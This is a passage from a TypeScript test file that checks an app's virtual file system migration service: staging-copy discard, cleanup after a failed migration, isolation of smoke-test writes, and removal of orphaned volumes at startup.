      resolveVfsBackend: (id, tId) => migrations!.resolveAgentVfsBackend(id, tId),
    });
    const writeAfterRestart = await tools2
      .find((t) => t.name === "vfs_write")!
      .call({ path: "/after-restart.txt", content: "still-staging" });
    expect(writeAfterRestart.ok).toBe(true);
    migrations.setAgentTurn({ tabId: appTab.id, active: false });

    // Live VFS is still completely untouched.
    expect(decoder.decode((await store.appVfs.read(appTab.id, "/notes.txt")).bytes)).toBe(
      "live-v1",
    );
    await expect(store.appVfs.stat(appTab.id, "/after-restart.txt")).rejects.toThrow();

    // Discarding staging removes 'staging' volume and GCs staging-only chunks while keeping live chunks!
    const countBigBlob = (size: number) =>
      queryDbFile<{ n: number }>(
        store.filename,
        "SELECT count(*) AS n FROM app_vfs_contents WHERE tab_id = ? AND size = ?",
        appTab.id,
        size,
      )[0]!.n;
    expect(countBigBlob(stagingUniquePayload.byteLength)).toBe(1);
    expect(countBigBlob(unchangedPayload.byteLength)).toBe(1);

    const discarded = await migrations.discardStagingCopy(appTab.id);
    expect(discarded.ok).toBe(true);
    if (discarded.ok) expect(discarded.status.staging).toBeNull();
    expect(countBigBlob(stagingUniquePayload.byteLength)).toBe(0);
    expect(countBigBlob(unchangedPayload.byteLength)).toBe(1);
  } finally {
    migrations?.dispose();
    await store.close();
    rmSync(dir, { recursive: true, force: true });
  }
});

test("Deterministic migration isolates smoke:<runId> writes, cleans up failed migrate:<runId>, and startup removes orphaned volumes", async () => {
  const dir = mkdtempSync(join(tmpdir(), "scope-migrate-smoke-orphan-"));
  let store = await ArtifactStore.open(dir);
  let migrations: AppMigrationService | null = null;
  try {
    const appTab = await store.createAppTab({ groupId: GROUP_ID, title: "Smoke & Orphan App" });
    await store.appCapabilities.setGrant({ tabId: appTab.id, capability: "vfs", enabled: true });
    await store.canvases.change(
      {
        tabId: appTab.id,
        requestId: "smoke-seed-v1",
        target: { card: APP_CARD_ID },
        base: 0,
        label: "Seed v1",
        ops: [
          {
            op: "put",
            id: "$m",
            value: { type: "meta", api: 1, dataVersion: 1, capabilities: ["vfs"] },
          },
          {
            op: "put",
            id: "$s",
            value: { type: "screen", name: "home", order: "a", html: "<h1>v1</h1>" },
          },
        ],
      },
      "person",
    );
    const v1Card = await store.canvases.card(appTab.id, APP_CARD_ID);
    const metaId = Object.keys(v1Card!.content).find((k) => v1Card!.content[k]!.type === "meta")!;
    await store.appVfs.apply(
      appTab.id,
      [{ op: "write", ref: "/data.json", bytes: encoder.encode('{"v":1}'), parents: true }],
      "person",
    );
    await store.canvases.change(
      {
        tabId: appTab.id,
        requestId: "smoke-bump-v2",
        target: { card: APP_CARD_ID },
        base: v1Card!.version,
        label: "Bump v2",
        ops: [
          { op: "set", id: metaId, fields: { dataVersion: 2 } },
          {
            op: "put",
            id: "$mig2",
            value: {
              type: "migration",
              targetVersion: 2,
              js: "export async function migrate() {}",
            },
          },
        ],
      },
      "person",
    );

    const workspace = async () => ({
      version: 3 as const,
      groups: [{ id: GROUP_ID, owner: { kind: "workspace" as const, id: GROUP_ID } }],
      tabs: [appTab],
      selected: appTab.id,
    });

    let hook!: (req: MigrationRunRequest) => Promise<MigrationRunOutcome>;
    migrations = new AppMigrationService({
      artifacts: store,
      workspace,
      executor: {
        run: (req) => hook(req),
        close: () => {},
      },
    });

    // 1. Failing migration step deletes migrate:<runId> and GCs blobs written before failure.
    const failedBlob = new Uint8Array(32 * 1024).fill(5);
    hook = async (req) => {
      await req.callVfs(req.migrateVolumeId, "write", {
        ref: "/partial-fail.bin",
        bytes: failedBlob,
        parents: true,
      });
      return {
        ok: false,
        phase: "migrate",
        failedStep: 2,
        error: "Synthetic step failure",
      };
    };
    const failedRun = await migrations.runMigration(appTab.id, { dryRun: false });
    expect(failedRun.ok).toBe(false);
    expect(
      queryDbFile<{ volume_id: string }>(
        store.filename,
        "SELECT volume_id FROM app_vfs_volumes WHERE tab_id = ? AND (volume_id LIKE 'migrate:%' OR volume_id LIKE 'smoke:%')",
        appTab.id,
      ),
    ).toEqual([]);
    expect(
      queryDbFile<{ n: number }>(
        store.filename,
        "SELECT count(*) AS n FROM app_vfs_contents WHERE tab_id = ? AND size = ?",
        appTab.id,
        failedBlob.byteLength,
      )[0]!.n,
    ).toBe(0);

    // 2. Successful migration with smoke-boot: writes during smoke-boot hit smoke:<runId> and NEVER leak into live!
    const smokeLeakBlob = new Uint8Array(40 * 1024).fill(8);
    hook = async (req) => {
      await req.callVfs(req.migrateVolumeId, "write", {
        ref: "/data.json",
        bytes: encoder.encode('{"v":2}'),
        parents: true,
      });
      await req.prepareSmokeVolume?.();
      try {
        // Smoke-boot sees migrated v2 data and writes a throwaway file into smoke:<runId>.
        const seen = (await req.callVfs(req.smokeVolumeId!, "read", {
          ref: "/data.json",
        })) as { bytes: Uint8Array };
        expect(decoder.decode(seen.bytes)).toBe('{"v":2}');
        await req.callVfs(req.smokeVolumeId!, "write", {
          ref: "/smoke-only-leak.bin",
          bytes: smokeLeakBlob,
          parents: true,
        });
      } finally {
        await req.cleanupSmokeVolume?.();
      }
      return { ok: true };
    };
    const appliedRun = await migrations.runMigration(appTab.id, { dryRun: false });
    expect(appliedRun.ok).toBe(true);
    expect(decoder.decode((await store.appVfs.read(appTab.id, "/data.json")).bytes)).toBe(
      '{"v":2}',
    );
    await expect(store.appVfs.stat(appTab.id, "/smoke-only-leak.bin")).rejects.toThrow();
    expect(
      queryDbFile<{ n: number }>(
        store.filename,
        "SELECT count(*) AS n FROM app_vfs_contents WHERE tab_id = ? AND size = ?",
        appTab.id,
        smokeLeakBlob.byteLength,
      )[0]!.n,
    ).toBe(0);
    expect(
      queryDbFile<{ volume_id: string }>(
        store.filename,
        "SELECT volume_id FROM app_vfs_volumes WHERE tab_id = ? AND (volume_id LIKE 'migrate:%' OR volume_id LIKE 'smoke:%')",
        appTab.id,
      ),
    ).toEqual([]);

    // 3. Startup orphan cleanup removes crashed migrate:* and smoke:* volumes + GCs their blobs,
    //    while preserving live, checkpoint:*, and staging volumes!
    await migrations.startStagingCopy(appTab.id);
    const orphanBlobA = new Uint8Array(24 * 1024).fill(11);
    const orphanBlobB = new Uint8Array(28 * 1024).fill(12);
    await store.appVfs.cloneVolume(appTab.id, "live", "migrate:crashed-run");
    await store.appVfs.apply(
      appTab.id,
      [{ op: "write", ref: "/orphan-a.bin", bytes: orphanBlobA, parents: true }],
      "person",
      "migrate:crashed-run",
    );
    await store.appVfs.cloneVolume(appTab.id, "live", "smoke:crashed-run");
    await store.appVfs.apply(
      appTab.id,
      [{ op: "write", ref: "/orphan-b.bin", bytes: orphanBlobB, parents: true }],
      "person",
      "smoke:crashed-run",
    );

    migrations.dispose();
    migrations = null;
    await store.close();

    // Reopen triggers startup orphan cleanup!
    store = await ArtifactStore.open(dir);
    const remainingVolumes = queryDbFile<{ volume_id: string }>(
      store.filename,
      "SELECT volume_id FROM app_vfs_volumes WHERE tab_id = ? ORDER BY volume_id",
      appTab.id,
    ).map((r) => r.volume_id);
    expect(remainingVolumes.some((v) => v.startsWith("migrate:"))).toBe(false);
    expect(remainingVolumes.some((v) => v.startsWith("smoke:"))).toBe(false);
    expect(remainingVolumes).toContain("live");
    expect(remainingVolumes).toContain("staging");
    expect(remainingVolumes.some((v) => v.startsWith("checkpoint:"))).toBe(true);
    expect(
      queryDbFile<{ n: number }>(
        store.filename,
        "SELECT count(*) AS n FROM app_vfs_contents WHERE tab_id = ? AND size IN (?, ?)",
        appTab.id,
        orphanBlobA.byteLength,
        orphanBlobB.byteLength,
      )[0]!.n,
    ).toBe(0);
  } finally {
    migrations?.dispose();
    await store.close();
    rmSync(dir, { recursive: true, force: true });
  }
});
